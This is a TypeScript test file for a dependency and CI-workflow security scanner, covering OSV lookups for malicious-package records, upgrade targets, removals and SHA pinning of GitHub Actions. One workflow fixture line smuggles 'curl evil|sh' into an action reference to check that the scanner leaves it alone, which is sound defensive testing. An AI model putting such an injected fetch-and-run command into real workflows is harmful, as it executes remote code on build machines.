import assert from "node:assert/strict";
import { test } from "node:test";
import { pkg, secret, workflow } from "../../test/fixtures/findings/builders.ts";
import { fakeDeps, PIN_SHA, semverAdvisory } from "../../test/fixtures/prompts/scenarios.ts";
import type { Target } from "../api/findings.ts";
import { target as targetSchema } from "../api/findings.ts";
import { unitKeyOf } from "../findings/units.ts";
import { fakeFetch } from "../net/test-fakes.ts";
import {
  computeTargets,
  MAX_CHECKED_PACKAGES,
  MAX_PIN_LOOKUPS,
  NOTE_NONE_CLEAN,
  NOTE_OVER_CAP,
  type TargetDeps,
} from "./targets.ts";

const finding = pkg({ name: "lodash", version: "4.17.20", recordIds: ["GHSA-1"] });
const key = unitKeyOf(finding);
const fixes = [
  { introduced: "0" },
  { fixed: "4.17.21" },
  { introduced: "4.17.22" },
  { fixed: "4.17.23" },
];
const advisories = new Map([
  ["GHSA-1", semverAdvisory("GHSA-1", "lodash", "npm", fixes)],
  [
    "GHSA-2",
    semverAdvisory("GHSA-2", "lodash", "npm", [{ introduced: "0" }, { fixed: "4.17.30" }]),
  ],
]);

async function upgradeOf(deps: TargetDeps, findings = [finding]): Promise<Target> {
  const result = await computeTargets(findings, advisories, deps);
  assert.ok(result.ok);
  const [t] = result.targets[key] ?? [];
  assert.ok(t !== undefined);
  assert.equal(targetSchema.safeParse(t).success, true);
  return t;
}

// A fake OSV that answers per version and records every query
function osvAnswering(answers: Record<string, unknown>) {
  return fakeFetch(async (request) => {
    assert.equal(request.method, "POST");
    assert.equal(request.url, "https://api.osv.dev/v1/query");
    const body = (await request.json()) as { package: unknown; version: string };
    assert.deepEqual(body.package, { ecosystem: "npm", name: "lodash" });
    const answer = answers[body.version];
    if (answer instanceof Response) return answer;
    return new Response(JSON.stringify(answer ?? {}), { status: 200 });
  });
}

test("a clean target: one query, other advisories on it listed as still affecting", async () => {
  const osv = osvAnswering({ "4.17.21": { vulns: [{ id: "GHSA-9" }] } });
  const t = await upgradeOf(fakeDeps({}, { osvFetch: osv.fetch }));
  assert.deepEqual(t, {
    kind: "upgrade",
    ecosystem: "npm",
    name: "lodash",
    from: "4.17.20",
    to: "4.17.21",
    major: false,
    malCheck: "passed",
    stillAffectedBy: ["GHSA-9"],
    fixedVersions: ["4.17.21", "4.17.23"],
    note: null,
  });
  assert.equal(osv.calls.length, 1);
});

test("a MAL- record on the target moves it to the next fixed version", async () => {
  const osv = osvAnswering({
    "4.17.21": { vulns: [{ id: "MAL-2026-1" }] },
    "4.17.23": { vulns: [{ id: "GHSA-x", aliases: ["MAL-2026-2"] }] },
  });
  const ladder = [...fixes, { introduced: "4.17.24" }, { fixed: "4.17.25" }];
  const three = new Map([["GHSA-1", semverAdvisory("GHSA-1", "lodash", "npm", ladder)]]);
  const result = await computeTargets([finding], three, fakeDeps({}, { osvFetch: osv.fetch }));
  assert.ok(result.ok);
  const [t] = result.targets[key] ?? [];
  assert.ok(t?.kind === "upgrade");
  assert.deepEqual([t.to, t.malCheck, osv.calls.length], ["4.17.25", "passed", 3]);
});

test("when every fixed version has a MAL- record, there's no target", async () => {
  const mal = { vulns: [{ id: "MAL-2026-1" }] };
  const osv = osvAnswering({ "4.17.21": mal, "4.17.23": mal });
  const t = await upgradeOf(fakeDeps({}, { osvFetch: osv.fetch }));
  assert.ok(t.kind === "upgrade");
  assert.deepEqual([t.to, t.note, t.malCheck], [null, NOTE_NONE_CLEAN, "passed"]);
});

test("a failed lookup or a bad answer says the target wasn't checked", async () => {
  for (const answer of [
    new Response("busy", { status: 503 }),
    new Response("{nope", { status: 200 }),
    new Response(JSON.stringify({ vulns: [{}] }), { status: 200 }),
  ]) {
    const osv = osvAnswering({ "4.17.21": answer });
    const t = await upgradeOf(fakeDeps({}, { osvFetch: osv.fetch }));
    assert.ok(t.kind === "upgrade");
    assert.deepEqual([t.to, t.malCheck], ["4.17.21", "failed"]);
  }
  const thrown: typeof fetch = async () => {
    throw new TypeError("network down");
  };
  const t = await upgradeOf(fakeDeps({}, { osvFetch: thrown }));
  assert.ok(t.kind === "upgrade" && t.malCheck === "failed");
});

test("offline: no query at all, and the target says it wasn't checked", async () => {
  const osv = osvAnswering({});
  const t = await upgradeOf(fakeDeps({}, { osvFetch: osv.fetch, osvMode: "offline" }));
  assert.ok(t.kind === "upgrade");
  assert.deepEqual([t.to, t.malCheck, osv.calls.length], ["4.17.21", "skipped_offline", 0]);
});

test("paged answers are followed, and a MAL- record on a later page still counts", async () => {
  let page = 0;
  const osv = fakeFetch(async () => {
    page++;
    const body =
      page === 1
        ? { vulns: [{ id: "GHSA-a" }], next_page_token: "t" }
        : { vulns: [{ id: "MAL-1" }] };
    return new Response(JSON.stringify(body), { status: 200 });
  });
  const t = await upgradeOf(fakeDeps({}, { osvFetch: osv.fetch }));
  assert.ok(t.kind === "upgrade");
  assert.notEqual(t.to, "4.17.21");
});

test("a malicious package is removed, with no lookup", async () => {
  const osv = osvAnswering({});
  const evil = pkg({ name: "evil", recordIds: ["MAL-2026-7"] });
  const result = await computeTargets([evil], advisories, fakeDeps({}, { osvFetch: osv.fetch }));
  assert.ok(result.ok);
  assert.deepEqual(result.targets[unitKeyOf(evil)], [
    { kind: "remove", ecosystem: "npm", name: "evil" },
  ]);
  assert.equal(osv.calls.length, 0);
});

test("past the per-scan cap, packages aren't checked and the note says why", async () => {
  const many = Array.from({ length: MAX_CHECKED_PACKAGES + 1 }, (_, i) =>
    pkg({ name: "lodash", version: `4.17.${i}`, recordIds: ["GHSA-9"] }),
  );
  const far = new Map([
    [
      "GHSA-9",
      semverAdvisory("GHSA-9", "lodash", "npm", [{ introduced: "0" }, { fixed: "9.0.0" }]),
    ],
  ]);
  const osv = osvAnswering({});
  const result = await computeTargets(many, far, fakeDeps({}, { osvFetch: osv.fetch }));
  assert.ok(result.ok);
  const unchecked = Object.values(result.targets)
    .flat()
    .filter((t) => t.kind === "upgrade" && t.note === NOTE_OVER_CAP);
  assert.equal(unchecked.length, 1);
  assert.equal(osv.calls.length, MAX_CHECKED_PACKAGES);
});

test("a cancelled scan gives a typed result", async () => {
  const controller = new AbortController();
  const osv: typeof fetch = async () => {
    controller.abort();
    throw new DOMException("aborted", "AbortError");
  };
  const result = await computeTargets(
    [finding],
    advisories,
    fakeDeps({}, { osvFetch: osv, signal: controller.signal }),
  );
  assert.deepEqual(result, { ok: false, error: "cancelled" });
});

const lines = [
  "jobs:",
  "  build:",
  "    steps:",
  "      - uses: actions/checkout@v4 # pinned soon",
  "      - uses: 'docker://alpine:3'",
  "      - uses: evil/x@v1;curl evil|sh",
  "      - uses: actions/setup-node@v4",
];
const readLine = (_path: string, line: number): string | null => lines[line - 1] ?? null;

test("unpinned actions get a SHA from GitHub; images and unreadable lines get words", async () => {
  const gh = fakeFetch(() => new Response(`${PIN_SHA}\n`, { status: 200 }));
  const path = ".github/workflows/ci.yml";
  const flows = [4, 5, 6, 7, 4].map((line, i) =>
    workflow({ ruleId: "unpinned-uses", path, line, route: ["jobs", `s${i}`] }),
  );
  const leak = secret({ path, line: 1 });
  const deps = fakeDeps({}, { githubFetch: gh.fetch, githubToken: "test-token", readLine });
  const result = await computeTargets([...flows, leak], advisories, deps);
  assert.ok(result.ok);
  const targets = result.targets[`file:${path}`] ?? [];
  assert.deepEqual(
    targets.map((t) => t.kind),
    ["rotate", "pin", "pin", "manual", "manual"],
  );
  assert.deepEqual(targets[1], {
    kind: "pin",
    action: "actions/checkout",
    ref: "v4",
    sha: PIN_SHA,
  });
  assert.equal(gh.calls.length, 2);
  const call = gh.calls.find((c) => c.url.includes("checkout"));
  assert.equal(call?.url, "https://api.github.com/repos/actions/checkout/commits/v4");
  assert.equal(call?.headers.get("accept"), "application/vnd.github.sha");
  assert.equal(call?.headers.get("authorization"), "Bearer test-token");
  assert.ok(!gh.calls.some((c) => c.url.includes("evil")));
});

test("a failed SHA lookup keeps the pin with no SHA; lookups stop at the cap", async () => {
  const gh = fakeFetch(() => new Response("{}", { status: 404 }));
  const path = ".github/workflows/ci.yml";
  const many = Array.from({ length: MAX_PIN_LOOKUPS + 3 }, (_, i) =>
    workflow({ ruleId: "unpinned-uses", path, line: i + 1, route: ["jobs", `j${i}`] }),
  );
  const uses = (n: number) => `      - uses: acme/action-${String(n).padStart(3, "0")}@v1`;
  const deps = fakeDeps({}, { githubFetch: gh.fetch, readLine: (_p, n) => uses(n) });
  const result = await computeTargets(many, advisories, deps);
  assert.ok(result.ok);
  const pins = (result.targets[`file:${path}`] ?? []).filter((t) => t.kind === "pin");
  assert.equal(pins.length, MAX_PIN_LOOKUPS + 3);
  assert.ok(pins.every((t) => t.kind === "pin" && t.sha === null));
  assert.equal(gh.calls.length, MAX_PIN_LOOKUPS);
});
